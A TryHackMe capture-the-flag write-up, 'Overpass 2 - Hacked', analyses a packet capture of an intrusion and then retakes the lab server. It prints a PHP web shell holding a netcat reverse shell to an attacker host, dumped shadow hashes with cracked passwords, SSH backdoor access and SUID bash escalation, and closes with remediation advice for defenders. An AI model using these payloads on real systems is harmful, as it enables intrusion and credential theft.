# Overpass 2 - Hacked — TryHackMe Writeup

**Platform:** TryHackMe | **Difficulty:** Easy | **Target IP:** 10.66.150.96 | **Attacker IP:** 192.168.131.193

## Machine info

![Machine info](images/01-machine-info.png)

## Summary

**Overpass 2 - Hacked** is a TryHackMe machine built around investigating a real intrusion before reclaiming the compromised server. A packet capture handed over by the SOC team documents the original attack step by step: a PHP web shell uploaded through a development endpoint, a reused password escalating to full sudo rights, stolen /etc/shadow hashes, and a custom SSH backdoor left behind for persistence. Reviewing the backdoor's own source code exposes the salted hashing scheme protecting it, and cracking that hash — alongside the stolen system hashes — hands back everything needed to log back into the production server through the very backdoor the attacker planted, and from there reach root through a leftover SUID binary.

**Attack chain:** PCAP Analysis → Reverse Shell Upload → Privilege Escalation to james → System Hash Cracking → Backdoor Source Code Review → Backdoor Hash Cracking → SSH Backdoor Access → SUID Binary → Root

## 1. PCAP Analysis — Reverse Shell Upload

Following the only TCP conversation carrying an HTTP file upload in the capture (Wireshark's Follow, then TCP Stream) exposed the exact request used to drop a web shell on the server:

```
POST /development/upload.php HTTP/1.1
Host: 192.168.170.159
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:68.0) Gecko/20100101 Firefox/68.0
Referer: http://192.168.170.159/development/
Content-Type: multipart/form-data; boundary=---------------------------1809049028579987031515260006

-----------------------------1809049028579987031515260006
Content-Disposition: form-data; name="fileToUpload"; filename="payload.php"
Content-Type: application/x-php

<?php exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.170.145 4242 >/tmp/f")?>

-----------------------------1809049028579987031515260006
Content-Disposition: form-data; name="submit"

Upload File
-----------------------------1809049028579987031515260006--

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

The file payload.php has been uploaded.
```

The uploaded payload is a reverse shell: it creates a named pipe and uses `nc` to connect a shell on the server back to the attacker's host on port 4242.

## 2. PCAP Analysis — Privilege Escalation to james

The reverse shell's TCP stream shows the attacker stabilizing their shell and enumerating the upload directory:

```
id

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

```
ls -lAh

total 8.0K
-rw-r--r-- 1 www-data www-data 51 Jul 21 17:48 .overpass
-rw-r--r-- 1 www-data www-data 99 Jul 21 20:34 payload.php
```

Alongside the uploaded `payload.php`, a hidden file, `.overpass`, was present. Reading it returned an obfuscated string:

```
cat .overpass

,LQ?2>6QiQ$JDE6>Q[QA2DDQiQH96?6G6C?@E62CE:?DE2?EQN.
```

The string is encoded with ROT47. Decoding it revealed a JSON object with a password:

```
[{"name":"System","pass":"whenevernoteartinstant"}]
```

That password worked to switch to the `james` account:

```
su james
```

With a shell as `james`, a sudo privilege check revealed unrestricted rights:

```
sudo -l

Matching Defaults entries for james on overpass-production:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User james may run the following commands on overpass-production:
    (ALL : ALL) ALL
```

That unrestricted sudo access was used to dump the system's password hashes:

```
sudo cat /etc/shadow

root:*:18295:0:99999:7:::
...
james:$6$7GS5e.yv$HqIH5MthpGWpczr3MnwDHlED8gbVSHt7ma8yxzBM8LuBReDV5e1Pu/VuRskugt1Ckul/SKGX.5PyMpzAYo3Cg/:18464:0:99999:7:::
paradox:$6$oRXQu43X$WaAj3Z/4sEPV1mJdHsyJkIZm1rjjnNxrY5c8GElJIjG7u36xSgMGwKA2woDIFudtyqY37YCyukiHJPhi4IU7H0:18464:0:99999:7:::
szymex:$6$B.EnuXiO$f/u00HosZIO3UQCEJplazoQtH8WJjSX/ooBjwmYfEOTcqCAlMjeFIgYWqR5Aj2vsfRyf6x1wXxKitcPUjcXlX/:18464:0:99999:7:::
bee:$6$.SqHrp6z$B4rWPi0Hkj0gbQMFujz1KHVs9VrSFu7AU9CxWrZV7GzH05tYPL1xRzUJlFHbyp0K9TAeY1M6niFseB9VLBWSo0:18464:0:99999:7:::
muirland:$6$SWybS8o2$9diveQinxy8PJQnGQQWbTNKeb2AiSp.i8KznuAjYbqI3q04Rf5hjHPer3weiC.2MrOj2o1Sw/fd2cu0kC6dUP.:18464:0:99999:7:::
```

## 3. PCAP Analysis — Website Defacement

A separate TCP stream shows the server itself pulling a file from a temporary HTTP server on the attacker's host:

```
GET /index.html HTTP/1.1
User-Agent: Wget/1.19.4 (linux-gnu)
Host: 192.168.170.145:8080

HTTP/1.0 200 OK
Server: SimpleHTTP/0.6 Python/3.8.3
Content-type: text/html

<head>
    <title>LOL Hacked</title>
    <style>
        body {
            font-family: 'Courier New', Courier, monospace;
            background: black;
            color: limegreen;
            display: flex;
            flex-direction: column;
            justify-content: center;
            text-align: center;
        }

        img {
            position: fixed;
            left: 50%;
            bottom: 0px;
            transform: translate(-50%, -0%);
            margin: 0 auto;
            max-width: 100vw;
            max-height: 100vh;
            margin: auto;
        }
    </style>
</head>

<body>
    <div>
        <h1>H4ck3d by CooctusClan</h1>
    </div>
    <div>
        <p>Secure your servers!</p>
    </div>
    <div><img src="cooctus.png"></div>
</body>
```

This is the page the attacker used to replace the site's homepage, crediting the defacement to "CooctusClan".

## 4. PCAP Analysis — Persistence via SSH Backdoor

With full sudo rights already in hand, the attacker set up a custom SSH backdoor for persistence instead of relying on james's password. A public tool was cloned directly onto the server:

```
git clone https://github.com/NinjaJc01/ssh-backdoor

Cloning into 'ssh-backdoor'...
remote: Enumerating objects: 18, done.
remote: Counting objects: 100% (18/18), done.
remote: Compressing objects: 100% (15/15), done.
remote: Total 18 (delta 4), reused 7 (delta 1), pack-reused 0
Unpacking objects: 100% (18/18), done.
```

A new key pair was generated for the backdoor's own SSH host key:

```
ssh-keygen

Generating public/private rsa key pair.
Enter file in which to save the key (/home/james/.ssh/id_rsa): id_rsa
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in id_rsa.
Your public key has been saved in id_rsa.pub.
The key fingerprint is:
SHA256:z0OyQNW5sa3rr6mR7yDMo1avzRRPcapaYwOxjttuZ58 james@overpass-production
```

The backdoor binary was then made executable:

```
chmod +x backdoor
```

And started, authenticated with a SHA-512 hash supplied via its `-a` option:

```
./backdoor -a 6d05358f090eea56a238af02e47d44ee5489d234810ef6240280857ec69712a3e5e370b8a41899d0196ade16c0d54327c5654019292cbfe0b5e98ad1fec71bed

SSH - 2020/07/21 20:36:56 Started SSH backdoor on 0.0.0.0:2222
```

## 5. Cracking the Stolen System Hashes

`hashcat --identify` confirmed the format of the five `/etc/shadow` entries dumped earlier:

```
hashcat --identify shadow.txt

The following hash-mode match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
   1800 | sha512crypt $6$, SHA512 (Unix)                             | Operating System
```

Run against that mode with the `fasttrack.txt` wordlist, four of the five cracked:

```
hashcat -m 1800 -a 0 shadow.txt /usr/share/wordlists/fasttrack.txt -O

$6$oRXQu43X$WaAj3Z/4sEPV1mJdHsyJkIZm1rjjnNxrY5c8GElJIjG7u36xSgMGwKA2woDIFudtyqY37YCyukiHJPhi4IU7H0:secuirty3
$6$.SqHrp6z$B4rWPi0Hkj0gbQMFujz1KHVs9VrSFu7AU9CxWrZV7GzH05tYPL1xRzUJlFHbyp0K9TAeY1M6niFseB9VLBWSo0:secret12
$6$SWybS8o2$9diveQinxy8PJQnGQQWbTNKeb2AiSp.i8KznuAjYbqI3q04Rf5hjHPer3weiC.2MrOj2o1Sw/fd2cu0kC6dUP.:1qaz2wsx
$6$B.EnuXiO$f/u00HosZIO3UQCEJplazoQtH8WJjSX/ooBjwmYfEOTcqCAlMjeFIgYWqR5Aj2vsfRyf6x1wXxKitcPUjcXlX/:abcd123
Recovered........: 4/5 (80.00%) Digests (total), 4/5 (80.00%) Digests (new), 4/5 (80.00%) Salts
```

The fifth hash, belonging to `james`, matched neither wordlist — but its password was already known from the decoded `.overpass` file.

## 6. Code Review — Backdoor Hashing Scheme

Reviewing the backdoor's own source code on GitHub confirmed exactly how its authentication works:

![Backdoor source code on GitHub](images/02-ssh-backdoor-source.png)

```
var hash string = "bdd04d9bb7621687f5df9001f5098eb22bf19eac4c2c30b6f23efed4d24807277d0f8bfccb9e77659103d78c56e66d2d7d8391dfc885d0e9b68acd01fc2170e3"

func hashPassword(password string, salt string) string {
	hash := sha512.Sum512([]byte(password + salt))
	return fmt.Sprintf("%x", hash)
}

func passwordHandler(_ ssh.Context, password string) bool {
	return verifyPass(hash, "1c362db832f3f864c8c2fe05f2002a05", password)
}
```

The `hash` variable's default value and the salt (`1c362db832f3f864c8c2fe05f2002a05`) are both hardcoded in `main.go`, and the hashing scheme itself is `sha512(password + salt)` — the same scheme protecting the hash the attacker supplied with `-a` in the PCAP. Notably, `passwordHandler` ignores the SSH username entirely, validating the password alone.

## 7. Cracking the Backdoor Authentication Hash

With the hash saved alongside its salt as `hash:salt`, `hashcat --identify` confirmed which mode the scheme read from `main.go` corresponds to:

```
hashcat --identify hash.txt

The following 11 hash-modes match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
   1710 | sha512($pass.$salt)                                        | Raw Hash salted and/or iterated
   1720 | sha512($salt.$pass)                                        | Raw Hash salted and/or iterated
   1740 | sha512($salt.utf16le($pass))                               | Raw Hash salted and/or iterated
  32410 | sha512(sha512($pass).$salt)                                | Raw Hash salted and/or iterated
  32420 | sha512(sha512_bin($pass).$salt)                            | Raw Hash salted and/or iterated
   1730 | sha512(utf16le($pass).$salt)                               | Raw Hash salted and/or iterated
   1750 | HMAC-SHA512 (key = $pass)                                  | Raw Hash authenticated
   1760 | HMAC-SHA512 (key = $salt)                                  | Raw Hash authenticated
  11850 | HMAC-Streebog-512 (key = $pass), big-endian                | Raw Hash authenticated
  11860 | HMAC-Streebog-512 (key = $salt), big-endian                | Raw Hash authenticated
  32600 | CubeCart (whirlpool($salt.$pass.$salt))                    | Forums, CMS, E-Commerce
```

Mode `1710` (`sha512($pass.$salt)`), the first candidate listed, is an exact match for the scheme read from the source. Running it against `rockyou.txt` cracked the hash immediately:

```
hashcat -m 1710 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

6d05358f090eea56a238af02e47d44ee5489d234810ef6240280857ec69712a3e5e370b8a41899d0196ade16c0d54327c5654019292cbfe0b5e98ad1fec71bed:1c362db832f3f864c8c2fe05f2002a05:november16
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

The backdoor's password is `november16`.

## 8. Counter-Attack — Regaining Access

With both passwords recovered, a full port scan of the production server confirmed the backdoor was still active, alongside the defaced website:

```
nmap -p- -sS -sV -sC -vvv -oN scan.txt 10.66.150.96

PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 e4:3a:be:ed:ff:a7:02:d2:6a:d6:d0:bb:7f:38:5e:cb (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCytc0lfgdX4r5ZxA8cr9Qi/66ppcB+fyEtT75IUtKC32Y/rpvBfFGRg9YxHVhKQKBDh1KlgXL3hJTJH1aqjEPtwXORQx+QmK5yFFQa524mKj3WzFZswUcDTk4s4F+m761x+QZMcb//UJhWuqiZ2QV+GW1UJsawrFhK3nogzIQ/eomxxR6TodNx2z2CzVahLULWcQjAMOKPAlqF5vsaoWk39Y4u9JDqA2JdEI2//kIb4RjuMbZDOtUDCgPypTCMgLKzIzAZQ54nWsHoUHoGUdPlon1mkVKgno/9cjZVwqveqQpQpO3DrQpjdB6xiCzBz34H9iUMvCEgJab64WkIGLGH
|   256 fc:6f:22:c2:13:4f:9c:62:4f:90:c9:3a:7e:77:d6:d4 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBGidEthZX/MDeUCmzLRQlezisPE1OceyHa6QBfwGnWirEYCdHM68kMGFlNJODkA7dunY+TUARD5WcjXMAN1iw7A=
|   256 15:fd:40:0a:65:59:a9:b5:0e:57:1b:23:0a:96:63:05 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPQ1lZqbCdY81xFaGZ1fwaVxJExe5+meLXraNAjwWTAm
80/tcp   open  http    syn-ack ttl 62 Apache httpd 2.4.29 ((Ubuntu))
| http-methods: 
|_  Supported Methods: OPTIONS HEAD GET POST
|_http-title: LOL Hacked
|_http-server-header: Apache/2.4.29 (Ubuntu)
2222/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.2p1 Debian 4 (protocol 2.0)
| ssh-hostkey: 
|   2048 a2:a6:d2:18:79:e3:b0:20:a2:4f:aa:b6:ac:2e:6b:f2 (RSA)
|_ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDlwW5RS5iWPR+x1AVz4TAWAr/fSvF3KC16voiHSUImF8fNiWT4Pcb5KADkmhssq4amO2uyN+gF9KpEbXrVj63hKdkJrF4lQnzlxX8mHeeg9CLWA1/zI1BZ8TDmC9h45K3DwJjcD8zb56JPDi20PoIjVe3zUe3lf2geBxsAyhR5Cs4vWWUBzyocdkFDu+QXirPJv5lxcuiPhUVyDQZtHOK9evrXOOpeZiYgpqxcYTqHk5JcZbrV1sTNU8mkQiJXuVDQO+hOoOO7yES3reMv0pDXtc/Cfz5ZHJuAaGhU/fawIjUBlIeXY3wjUJe3UYgm1qE/idyq+9rU5TVApjxo+mjR
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The HTTP service's title confirmed the site was still showing the defaced page, and loading it directly showed the full message left behind:

![Production site still defaced](images/03-defacement.png)

With the backdoor confirmed on port 2222, connecting to it required explicitly allowing the deprecated `ssh-rsa` host key algorithm, then authenticating with the cracked backdoor password — the backdoor's `passwordHandler` ignores the username entirely, so any username works:

```
ssh -o HostKeyAlgorithms=+ssh-rsa james@10.66.150.96 -p 2222
```

![SSH access through the backdoor](images/04-ssh-backdoor-access.png)

`user.txt` was readable immediately from james's home directory:

![user flag](images/05-user-flag.png)

## 9. Privilege Escalation to Root — SUID Bash

A search for SUID binaries turned up a pre-existing, root-owned copy of bash left in james's home directory:

```
find / -perm -4000 2>/dev/null

/usr/bin/chsh
/usr/bin/sudo
/usr/bin/chfn
/usr/bin/pkexec
/usr/bin/traceroute6.iputils
/usr/bin/newuidmap
/usr/bin/newgidmap
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/at
/usr/bin/newgrp
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/eject/dmcrypt-get-device
/bin/mount
/bin/fusermount
/bin/su
/bin/ping
/bin/umount
/home/james/.suid_bash
```

Its permissions confirmed the SUID bit was set, owned by root:

```
-rwsr-sr-x 1 root  root  1113504 Jul 22  2020 .suid_bash
```

Running it with `-p` to preserve the inherited privileges dropped straight into a root shell:

![SUID bash dropping into a root shell](images/06-suid-bash.png)

Reading `root.txt` directly confirmed full access:

![root flag](images/07-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| A development upload endpoint (`/development/upload.php`) accepted arbitrary file uploads, including a PHP web shell | Remove or properly restrict development/testing endpoints before deploying to production, and validate uploaded file types server-side |
| A password (`whenevernoteartinstant`) was reused across an obfuscated local file, the OS account, and `sudo` authentication | Enforce unique credentials per account/purpose, and avoid storing them in reversible encodings like ROT47 |
| `james` was granted unrestricted sudo rights (`(ALL : ALL) ALL`) | Apply least-privilege sudoers rules instead of blanket `ALL` grants |
| `/etc/shadow` password hashes were exposed and most were crackable with a small wordlist | Enforce stronger password policies and monitor for unauthorized reads of `/etc/shadow` |
| A custom, unauthorized SSH backdoor (listening on port 2222) was installed for persistence, authenticated with a salted hash hardcoded in the tool's own source | Monitor for unexpected listening services and binaries, and rotate credentials and audit for backdoors after any confirmed compromise |
| A root-owned SUID copy of bash (`.suid_bash`) was left on the host | Regularly audit for unauthorized SUID binaries (`find / -perm -4000`) and remove them |
